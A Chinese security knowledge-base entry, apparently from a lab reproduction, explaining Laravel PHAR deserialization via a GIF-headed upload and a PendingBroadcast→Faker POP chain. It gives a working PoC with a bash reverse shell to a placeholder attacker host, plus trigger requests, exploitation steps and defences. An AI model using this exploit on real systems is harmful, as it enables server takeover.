---
id: web-php-deserialization-laravel-pendingbroadcast-faker-phar-upload-file-exists
title: Laravel PHAR 反序列化 Getshell：上传 GIF 头 PHAR 后用 path/filename 拼 phar:// 触发 file_exists，经 PendingBroadcast→Faker Generator POP 链执行 system
type: scenario
domain: web
path: web/php/deserialization
technique: laravel-pendingbroadcast-faker-phar-upload-file-exists
tags:
- php
- laravel
- phar
- deserialization
- pop-chain
- faker
- file-exists
- upload
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:06:34+08:00'
  notes: 已对照原文与 2 张截图核对：PendingBroadcast 析构→fire→Faker __call→format→call_user_func_array 链、GIF89a PHAR stub 生成、path/filename 拼 phar:// 触发 file_exists 与 POST /check 抓包一致；原文为靶场复现，前置提权仅外链未展开，PoC 未在本机复跑
url: /docs/web/php/deserialization/web-php-deserialization-laravel-pendingbroadcast-faker-phar-upload-file-exists/
draft: false
kb_aliases:
- Laravel PHAR 反序列化
- PendingBroadcast Faker Generator POP
- phar:// file_exists getshell
- GIF89a phar 上传
- PendingBroadcast __destruct fire
- Faker __call call_user_func_array
- path filename phar 触发
---

## 一句话结论

Laravel 应用把用户可控的 `path` 与 `filename` 拼进 `file_exists()` 时，传 `path=phar:///<上传目录>/3.gif&filename=/1.txt` 会以 phar 流包装器打开该文件并反序列化其 metadata；metadata 里放 `Illuminate\Broadcasting\PendingBroadcast`（`events` 指向 `Faker\Generator`、`event` 为命令），`__destruct` 调 `$events->fire($event)` → Faker `__call('fire')` → `format()` → `call_user_func_array($this->formatters['fire'], [$event])`，设 `formatters['fire']='system'` 即命令执行。PHAR 文件的 stub 写成 `GIF89a<?php __HALT_COMPILER(); ?>` 并以 `.gif` 上传，即可绕过图片后缀/类型检查。

## 原理

- **PHAR metadata 反序列化**：PHP 的 `phar://` 流包装器在访问 phar 内文件（`file_exists`/`file_get_contents`/`fopen`/`is_dir` 等文件操作）时会加载 phar 并反序列化其 metadata（`setMetadata()` 写入的任意对象）。攻击者把自己构造的对象图写进 metadata，一旦服务端对可控路径调用文件函数且路径以 `phar://` 开头，反序列化即发生。触发路径需要能指向 phar 内部的一个文件名（本例 metadata 外 `addFromString('1.txt','text')`，所以 `…/3.gif/1.txt`）。
- **POP 链起点 `PendingBroadcast::__destruct`**（Illuminate\Broadcasting\PendingBroadcast）：
  ```php
  public function __destruct() { $this->events->fire($this->event); }
  ```
  `events`、`event` 均可经反序列化任意赋值。
- **转 Faker Generator**：把 `events` 设为 `Faker\Generator` 实例，它没有 `fire` 方法 → PHP 调 `__call('fire', [$event])` → `format($method, $attributes)` → `call_user_func_array($this->getFormatter($formatter), $arguments)`。
- **getFormatter 直接取 formatters**：
  ```php
  if (isset($this->formatters[$formatter])) { return $this->formatters[$formatter]; }
  ```
  设置 `$formatters = ['fire' => 'system']` 后，`call_user_func_array('system', ['bash -c ...'])` 直接执行命令。`event` 就是命令字符串，两个参数都可控。
- **PHAR 多态文件**：用 `new Phar('./1.phar')` 生成，`setStub('GIF89a<?php __HALT_COMPILER(); ?>')` 让文件以 GIF89a 魔数开头（过图片白名单/类型检查），`setMetadata($pb)` 写入对象图，`addFromString('1.txt','text')` 提供可触发内部路径，`stopBuffering()` 后 `rename('./1.phar','3.gif')`；上传后落在 Web 可访问的 `storage/app/public/3.gif`。
- **整条链**：上传 `3.gif` → 请求携带 `path=phar:///usr/share/nginx/html/storage/app/public/3.gif&filename=/1.txt` → 服务端 `file_exists($path.$filename)` → phar 反序列化 metadata → `PendingBroadcast::__destruct` → Faker `__call` → `call_user_func_array('system', [命令])` → 反弹 shell。
- **前置**：该上传功能在示例中受 `$this->middleware(['auth', 'admin'])` 保护，需要管理员会话；文中直接注释掉中间件便于复现（SQL 注入变管理员的过程为外链引用，不在本文范围）。

## 触发条件

- PHP 支持 `phar://` 流包装器且版本允许文件操作自动反序列化 metadata（PHP 8.0 起不再自动反序列化，需另行调用 `getMetadata()`）。
- 存在接收用户可控路径的文件操作（如 `file_exists($path.$filename)`、`is_file`、`file_get_contents`），可注入 `phar://` 前缀。
- 应用使用 Laravel（含 `Illuminate\Broadcasting\PendingBroadcast`）且依赖 `Faker\Generator`（dev-laravel/faker 在 Composer 依赖里被自动加载）。
- 目标 Faker 版本的 `Generator::__wakeup()` 不会把 `formatters` 置空（老版本如此）；否则需 R 引用写回绕过。
- 上传功能允许 `.gif`（或不做内容重编码/类型校验），使 GIF 头 PHAR 可落盘到已知路径。

## 利用步骤

1. 取得可访问上传功能（示例需管理员；`UploadController` 有 `auth`/`admin` 中间件）。
2. 本地生成 PHAR 多态文件 `3.gif`（见 PoC）：stub `GIF89a<?php __HALT_COMPILER(); ?>`，metadata 放 `PendingBroadcast(Generator(['fire'=>'system']), 命令)`，内部文件 `1.txt`。
3. 上传 `3.gif`，确认落盘路径（示例 `/usr/share/nginx/html/storage/app/public/3.gif`）。
4. 监听反弹端口（`nc -lvp 9999`）。
5. 向校验接口发请求，控制 `path` 与 `filename`：`path=phar:///<上传路径>/3.gif&filename=/1.txt`（表单带 CSRF `_token`、cookie）。
6. 服务端 `file_exists("phar://…/3.gif/1.txt")` 触发反序列化与 POP 链，`system("bash -c …")` 反弹 shell；`ls`、读取目标文件。

## PoC

```php
<?php
namespace Illuminate\Broadcasting {
    class PendingBroadcast {
        protected $events;
        protected $event;
        public function __construct($events, $event) { $this->event = $event; $this->events = $events; }
        public function __destruct() { $this->events->fire($this->event); }
    }
}
namespace Faker {
    class Generator {
        protected $formatters;
        function __construct($forma) { $this->formatters = $forma; }
        public function format($formatter, $arguments = array()) {
            return call_user_func_array($this->getFormatter($formatter), $arguments);
        }
        public function getFormatter($formatter) {
            if (isset($this->formatters[$formatter])) { return $this->formatters[$formatter]; }
        }
        public function __call($method, $attributes) { return $this->format($method, $attributes); }
    }
}
namespace {
    $fs = array("fire" => "system");
    $gen = new Faker\Generator($fs);
    $pb = new Illuminate\Broadcasting\PendingBroadcast(
        $gen, "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/9999 0>&1'"
    );
    $p = new Phar('./1.phar', 0);
    $p->startBuffering();
    $p->setStub('GIF89a<?php __HALT_COMPILER(); ?>');
    $p->setMetadata($pb);
    $p->addFromString('1.txt', 'text');
    $p->stopBuffering();
    rename('./1.phar', '3.gif');
}
?>
```

```http
POST /check HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: laravel_session=<...>; XSRF-TOKEN=<...>

path=phar:///usr/share/nginx/html/storage/app/public/3.gif&filename=/1.txt&_token=<csrf>
```

## 变体与关联

- **POP 链变体**：Laravel 不同版本里 `PendingBroadcast::__destruct` 调用的可能是 `fire`（旧版）或 `dispatch`（新版），Faker `formatters` 的键随之为 `fire`/`dispatch`；`formatters` 值不限于 `system`，也可 `file_put_contents` 等任意函数。
- **Faker `__wakeup` 置空 formatters 的版本**：需要 R 引用 + Symfony CollectionConfigurator 写回的对冲链（[[web-php-deserialization-laravel54-pendingbroadcast-faker-wakeup-reference-bypass]]、[[web-php-deserialization-laravel918-pendingbroadcast-faker-smimepart-wakeup-reference-rce]]）。
- **其他触发面**：`phar://` 也可由 `file_get_contents`/`getimagesize`/`is_file` 等触发（[[web-php-deserialization-lightcms-catchimage-phar-url-in-url-rce]]、[[web-php-deserialization-phar-getimagesize-sandbox-upload-include-once-rce]]、[[web-php-deserialization-phar-file-exists-rmdirr-zip-upload-thinkphp51-rce]]）；PHAR stub 用 GIF 头绕过上传校验的通用手法见 [[web-php-deserialization-phar-gif8-stub-inner-php-suffix-bypass]]。
- **同框架其他 POP**：[[web-php-deserialization-laravel54-pendingbroadcast-validator-extensions-call-rce]]、[[web-php-deserialization-laravel51-windowspipes-view-validgenerator-system]]。
- **边界**：PHP 8.0+ 文件操作不再自动反序列化 phar metadata；服务端对路径做白名单/强制 basename/禁用 `phar://` 时失效；Faker 不存在的精简依赖下链断。

## 检测与防御

- **修复**：不要把用户输入拼进文件操作；对 `path`/`filename` 做白名单、`basename` 化并限制目录；拒绝含 `phar://`、`..`、`://` 的路径。
- **加固**：上传图片重新编码/二次渲染破坏 PHAR 结构；限制上传后缀与魔数双校验；禁用 `phar` 流包装器（`stream_wrapper_unregister('phar')`）；升级 PHP 8.0+；管理功能严格鉴权。
- **检测**：请求参数出现 `phar://`、`file_exists` 相关接口的异常 path/filename；上传文件以 `GIF89a` 开头却含 `__HALT_COMPILER`/`__PHP_Incomplete_Class`；Faker/PendingBroadcast 类出现在反序列化上下文；短时间内部署后出现出站反向连接。
